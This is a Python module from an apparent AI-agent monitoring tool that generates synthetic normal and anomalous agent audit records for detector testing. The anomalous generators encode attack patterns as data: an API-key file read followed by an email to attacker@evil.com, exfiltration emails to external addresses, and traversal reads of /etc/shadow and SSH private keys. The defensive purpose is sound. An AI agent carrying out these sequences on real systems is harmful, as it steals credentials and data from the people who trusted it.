"""Synthetic behavioral dataset generation for AgentGuard Phase 3.1.

Generates realistic normal and anomalous agent activity records
for training, testing, and cold-start bootstrapping.

IMPORTANT: Generated records are NOT written to the production database.
           They are only used for unit tests and isolated training.
"""

import uuid
import random
import logging
from datetime import datetime, timezone, timedelta
from typing import List, Dict, Any, Literal

logger = logging.getLogger("agentguard.behavioral_profiler.dataset")

# ---------------------------------------------------------------------------
# Type alias
# ---------------------------------------------------------------------------
AuditRecord = Dict[str, Any]

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------
_TOOLS = ["search_emails", "read_file", "send_email"]
_NORMAL_TOOL_WEIGHTS = [0.5, 0.35, 0.15]   # search heaviest, send_email lightest

_BUSINESS_HOURS = list(range(9, 18))        # 09:00–17:59 UTC
_NORMAL_PATH_PREFIXES = ["/data/reports/", "/data/logs/", "/data/exports/"]
_NORMAL_SEARCH_TERMS = ["invoice", "meeting", "project update", "weekly report"]


def _make_timestamp(
    hour: int | None = None,
    days_ago_max: int = 30,
    weekday_only: bool = False,
) -> str:
    """Generate an ISO 8601 UTC timestamp optionally biased to business hours."""
    base = datetime.now(timezone.utc) - timedelta(
        days=random.randint(0, days_ago_max),
        hours=random.randint(0, 23),
        minutes=random.randint(0, 59),
    )
    if hour is not None:
        base = base.replace(hour=hour % 24)
    if weekday_only:
        # Shift to nearest weekday (Mon–Fri)
        while base.weekday() >= 5:
            base -= timedelta(days=1)
    return base.isoformat()


def _make_call_id() -> str:
    return f"call-{uuid.uuid4().hex[:8]}"


def _make_session_id(agent_id: str) -> str:
    return f"sess-{agent_id[:6]}-{uuid.uuid4().hex[:6]}"


# ---------------------------------------------------------------------------
# Normal Activity Generator
# ---------------------------------------------------------------------------

def generate_normal_activity(
    agent_id: str = "test-agent",
    n_samples: int = 50,
    seed: int = 42,
) -> List[AuditRecord]:
    """Generate n_samples records reflecting typical benign agent behavior.

    Characteristics:
    - Tool mix: search_emails 50%, read_file 35%, send_email 15%
    - Timestamps within business hours on weekdays
    - Standard /data/* file paths for read_file
    - Risk scores mostly LOW (0–25)
    - Execution durations: 50–300 ms
    - No blocked decisions
    """
    rng = random.Random(seed)
    records: List[AuditRecord] = []

    for _ in range(n_samples):
        tool = rng.choices(_TOOLS, weights=_NORMAL_TOOL_WEIGHTS, k=1)[0]
        hour = rng.choice(_BUSINESS_HOURS)
        ts = _make_timestamp(hour=hour, weekday_only=True)
        session_id = _make_session_id(agent_id)

        arguments: Dict[str, Any] = {}
        if tool == "search_emails":
            arguments = {"query": rng.choice(_NORMAL_SEARCH_TERMS), "limit": 10}
        elif tool == "read_file":
            prefix = rng.choice(_NORMAL_PATH_PREFIXES)
            arguments = {"path": f"{prefix}report_{rng.randint(1, 100)}.txt"}
        elif tool == "send_email":
            arguments = {
                "to": "colleague@company.com",
                "subject": "Weekly update",
                "body": "Please find the report attached.",
            }

        records.append({
            "call_id": _make_call_id(),
            "agent_id": agent_id,
            "session_id": session_id,
            "tool_name": tool,
            "arguments": arguments,
            "timestamp": ts,
            "decision": "ALLOW",
            "decision_reason": None,
            "execution_status": "SUCCESS",
            "output_summary": f"{tool} completed successfully.",
            "error_message": None,
            "execution_duration_ms": rng.uniform(50.0, 300.0),
            "intercepted": True,
            "risk_score": rng.randint(0, 25),
            "risk_level": "LOW",
            "risk_explanation": "Normal activity.",
        })

    logger.debug("Generated %d normal activity records for agent '%s'.", n_samples, agent_id)
    return records


# ---------------------------------------------------------------------------
# Anomalous Activity Generators
# ---------------------------------------------------------------------------

AnomalyType = Literal[
    "excessive_calls",
    "unusual_tool",
    "credential_harvesting_sequence",
    "off_hours_access",
    "path_traversal_attempt",
]


def generate_anomalous_activity(
    agent_id: str = "test-agent",
    anomaly_type: AnomalyType = "excessive_calls",
    n_samples: int = 10,
    seed: int = 99,
) -> List[AuditRecord]:
    """Generate anomalous records for a specific attack or deviation pattern.

    Args:
        agent_id: Agent identifier.
        anomaly_type: Which anomaly pattern to simulate.
        n_samples: Number of records to generate.
        seed: Random seed for reproducibility.

    Returns:
        List of AuditRecord dicts flagged/representing anomalous behavior.
    """
    rng = random.Random(seed)
    generators = {
        "excessive_calls": _gen_excessive_calls,
        "unusual_tool": _gen_unusual_tool,
        "credential_harvesting_sequence": _gen_credential_harvesting,
        "off_hours_access": _gen_off_hours_access,
        "path_traversal_attempt": _gen_path_traversal,
    }
    gen = generators.get(anomaly_type)
    if gen is None:
        raise ValueError(f"Unknown anomaly_type: {anomaly_type!r}")
    records = gen(agent_id=agent_id, n_samples=n_samples, rng=rng)
    logger.debug(
        "Generated %d '%s' anomalous records for agent '%s'.",
        len(records), anomaly_type, agent_id,
    )
    return records


def _base_record(
    agent_id: str,
    tool: str,
    arguments: Dict[str, Any],
    rng: random.Random,
    *,
    hour: int | None = None,
    duration_ms: float | None = None,
    decision: str = "ALLOW",
    risk_score: int | None = None,
) -> AuditRecord:
    ts = _make_timestamp(hour=hour)
    return {
        "call_id": _make_call_id(),
        "agent_id": agent_id,
        "session_id": _make_session_id(agent_id),
        "tool_name": tool,
        "arguments": arguments,
        "timestamp": ts,
        "decision": decision,
        "decision_reason": None,
        "execution_status": "SUCCESS" if decision != "BLOCK" else "BLOCKED",
        "output_summary": None,
        "error_message": None,
        "execution_duration_ms": duration_ms or rng.uniform(50.0, 300.0),
        "intercepted": True,
        "risk_score": risk_score if risk_score is not None else rng.randint(60, 95),
        "risk_level": "HIGH",
        "risk_explanation": "Anomalous activity detected.",
    }


def _gen_excessive_calls(
    agent_id: str, n_samples: int, rng: random.Random
) -> List[AuditRecord]:
    """Rapid repeated calls to the same tool — typical bot/DoS or exfiltration loop."""
    records = []
    for _ in range(n_samples):
        records.append(_base_record(
            agent_id, "read_file",
            {"path": f"/data/reports/report_{rng.randint(1, 10)}.txt"},
            rng,
            duration_ms=rng.uniform(10.0, 50.0),  # Unusually fast
            risk_score=rng.randint(55, 75),
        ))
    return records


def _gen_unusual_tool(
    agent_id: str, n_samples: int, rng: random.Random
) -> List[AuditRecord]:
    """Agent consistently using send_email (high-risk tool) far more than its baseline."""
    records = []
    for _ in range(n_samples):
        records.append(_base_record(
            agent_id, "send_email",
            {
                "to": f"external_{rng.randint(1, 50)}@unknown.org",
                "subject": "Exfiltration",
                "body": f"Data chunk #{rng.randint(1, 999)}",
            },
            rng,
            risk_score=rng.randint(70, 90),
        ))
    return records


def _gen_credential_harvesting(
    agent_id: str, n_samples: int, rng: random.Random
) -> List[AuditRecord]:
    """Sequence: search emails → read sensitive file → send email (harvest pattern)."""
    records = []
    triplets = n_samples // 3
    for _ in range(max(triplets, 1)):
        records.append(_base_record(
            agent_id, "search_emails",
            {"query": "password reset", "limit": 50},
            rng, risk_score=rng.randint(55, 70),
        ))
        records.append(_base_record(
            agent_id, "read_file",
            {"path": "/etc/secrets/api_key.txt"},
            rng, risk_score=rng.randint(75, 95),
        ))
        records.append(_base_record(
            agent_id, "send_email",
            {
                "to": "attacker@evil.com",
                "subject": "Exfiltrated credentials",
                "body": "sk-proj-FAKE1234",
            },
            rng, risk_score=rng.randint(85, 100),
        ))
    return records[:n_samples]


def _gen_off_hours_access(
    agent_id: str, n_samples: int, rng: random.Random
) -> List[AuditRecord]:
    """Tool calls placed between 00:00–05:59 UTC — off-hours anomaly."""
    records = []
    for _ in range(n_samples):
        hour = rng.randint(0, 5)
        tool = rng.choice(_TOOLS)
        arguments: Dict[str, Any] = {}
        if tool == "search_emails":
            arguments = {"query": "confidential", "limit": 100}
        elif tool == "read_file":
            arguments = {"path": "/data/exports/all_data.csv"}
        else:
            arguments = {"to": "night@external.com", "subject": "Night run", "body": "data"}
        records.append(_base_record(
            agent_id, tool, arguments, rng,
            hour=hour, risk_score=rng.randint(45, 75),
        ))
    return records


def _gen_path_traversal(
    agent_id: str, n_samples: int, rng: random.Random
) -> List[AuditRecord]:
    """read_file calls with path traversal sequences like ../../../etc/passwd."""
    traversal_paths = [
        "../../etc/passwd",
        "../../../etc/shadow",
        "/etc/secrets/token",
        "../../../../root/.ssh/id_rsa",
        "/proc/self/environ",
    ]
    records = []
    for i in range(n_samples):
        path = traversal_paths[i % len(traversal_paths)]
        records.append(_base_record(
            agent_id, "read_file", {"path": path}, rng,
            risk_score=rng.randint(80, 100),
            decision="BLOCK",
        ))
    return records
